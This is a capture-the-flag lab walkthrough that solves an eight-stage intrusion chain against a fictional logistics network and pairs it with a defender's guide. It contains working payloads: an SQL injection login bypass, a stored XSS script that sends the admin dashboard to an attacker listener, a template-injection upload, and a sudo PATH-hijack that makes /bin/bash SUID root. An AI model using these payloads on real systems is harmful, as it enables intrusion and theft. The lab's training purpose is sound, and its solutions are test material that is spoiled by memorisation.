# Walkthrough

> **Spoilers.** This is the complete intended solution. If you would rather be
> nudged, use [HINTS.md](HINTS.md) instead and come back only when you are
> stuck. Flag values differ per build; we show the format, not the value.

We work the chain in order. Each stage ends by handing us what the next one
needs. Throughout, we also note what a defender would see — the
[defender's guide](DEFENDER-GUIDE.md) covers that side in full.

---

## Stage 1 — Into the portal

We start with nothing but the public partner portal on the perimeter host. We
read what the site exposes to visitors first: the `robots.txt` file points at a
staging area, and the page source mentions a leftover backup under
`/static/legacy/`. We retrieve it and find an old copy of the login handler. The
agent login builds its query by pasting our input straight into the SQL, and the
backup names a test account, `agent01`.

We log in as that agent without a password by closing the username string and
commenting out the rest of the query:

```
username:  agent01' --
password:  (anything)
```

We land in the agent portal. **What we gained:** an authenticated agent session,
and with it the shipment-notes feature.

## Stage 2 — A note someone else reads  ★ web flag

Agents attach notes to shipments, and a supervisor reviews new notes shortly
after they are filed. Our note is rendered in the supervisor's session exactly
as we write it, so we can run script in their browser. The supervisor's session
reaches an area we cannot — the operations dashboard, where the web flag sits.

We file a note that, when the supervisor opens it, fetches that dashboard and
sends the contents back to a listener we run on our workstation:

```html
<script>
fetch('/admin/dashboard').then(r => r.text())
  .then(t => { new Image().src = 'http://10.10.10.1:8099/x?d=' + encodeURIComponent(t); });
</script>
```

We start a simple listener on our workstation, file the note, and wait for the
review cycle. The dashboard comes back to us, and the **web flag** is in it.
(Equivalently, we can read the supervisor's session cookie, since it is not
protected from script, and reuse it ourselves.)

**What we gained:** the web flag and the contents of the operations dashboard,
which includes the file-upload feature used next.

## Stage 3 — An image that runs

The dashboard lets a supervisor upload a label template as an image. Upload
validation only checks the leading bytes of the file, and a preview feature
renders the uploaded file as a template. We craft a file that is a valid image at
the front and carries a template expression in its body, so it passes the image
check and still executes when previewed.

We upload the crafted file and trigger its preview. The expression evaluates on
the server, giving us command execution as the web service account on the
perimeter host, and from there an interactive shell.

**What we gained:** a shell on the perimeter host.

## Stage 4 — What the host remembers

With a foothold on the host, we look where operations leave things behind. Under
`/var/backups/ops` we find a packet capture left by a nightly job. Following the
recorded session, we see an internal file sync that authenticated in the clear,
and we read the service account's name and password, `svc-sync`.

**What we gained:** credentials for an internal account.

## Stage 5 — Inward  ★ user flag

The recovered account is not useful on the perimeter host, but the same name and
password are reused for remote access to the internal host — which accepts
connections only from the perimeter, so we pivot through our foothold. We open a
session on the internal host as `svc-sync`:

```
ssh svc-sync@10.10.10.20
```

The **user flag** is in the account's home directory.

**What we gained:** an unprivileged shell on the internal host.

## Stage 6 — History that was never really deleted

The team keeps its automation in an internal repository, and our account can read
a working copy under `/opt/src/meridian-infra`. The project history shows a
deploy credential that an engineer once hardcoded into a script and later
removed. Removing it from the current files did not remove it from history:

```
git -C /opt/src/meridian-infra log -p -- deploy/release.sh
```

The removed line reveals the `ops-deploy` account's password. (The same secret
also sits in `config/ops.enc`, an encrypted file whose key is derived from a
short code — recoverable either way.) We switch to that account.

**What we gained:** a second, more privileged internal account.

## Stage 7 — The store the last account could not open

As `ops-deploy` we can read `/opt/vault`, which the previous account could not.
It holds an encrypted blob and the small program that unlocks it. That program
shows the key is derived from a fixed value and a short numeric code — short
enough to try every possibility. We recover the code, decrypt the store, and
read the `svc-admin` account's password. We switch to that account.

**What we gained:** the account trusted with a privileged maintenance task.

## Stage 8 — To root  ★ root flag

The `svc-admin` account is allowed to run one maintenance task as root without a
password. We inspect what, exactly:

```
sudo -l
```

It is a backup helper. Reading it, we see it calls a common archiving command by
name rather than by full path, and the elevated environment is not reset — so the
command is resolved using our own search path. We place our own program with that
name ahead of the real one and run the helper:

```
mkdir -p /tmp/.cache/bin
printf '#!/bin/bash\nchmod u+s /bin/bash\n' > /tmp/.cache/bin/tar
chmod +x /tmp/.cache/bin/tar
export PATH=/tmp/.cache/bin:$PATH
sudo /usr/local/bin/meridian-maint
```

Our program runs as root. We use the resulting elevated shell to read the
**root flag**:

```
/bin/bash -p
cat /root/root.txt
```

**What we gained:** full control of the internal host, and the end of the chain.

---

## After the chain

We recommend turning the engagement around. Each stage above left a trace on the
defender host; some of those traces already raise an alert, and some do not. The
[defender's guide](DEFENDER-GUIDE.md) walks through the telemetry, shows which
detections fire, and points you at the ones we deliberately left unwritten so you
can author them yourself.
